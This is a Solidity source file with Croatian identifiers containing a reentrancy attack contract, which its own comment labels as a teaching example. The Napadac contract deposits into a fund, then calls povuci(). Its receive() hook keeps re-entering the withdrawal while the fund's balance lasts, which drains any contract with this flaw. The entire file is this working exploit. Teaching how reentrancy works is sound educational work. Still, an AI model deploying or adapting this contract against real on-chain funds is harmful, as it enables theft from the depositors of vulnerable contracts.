// SPDX-License-Identifier: MIT
pragma solidity >=0.8.27 <0.10.0;

interface IFond {
    function polozi() external payable;
    function povuci() external;
}

// Napadački ugovor za nastavni primjer: pri svakoj uplati ponovno ulazi u povuci().
contract Napadac {
    IFond public immutable fond;
    uint256 public ulazaka;

    constructor(IFond fond_) {
        fond = fond_;
    }

    function napadni() external payable {
        fond.polozi{value: msg.value}();
        fond.povuci();
    }

    receive() external payable {
        ulazaka++;
        if (address(fond).balance >= msg.value) {
            fond.povuci();
        }
    }
}
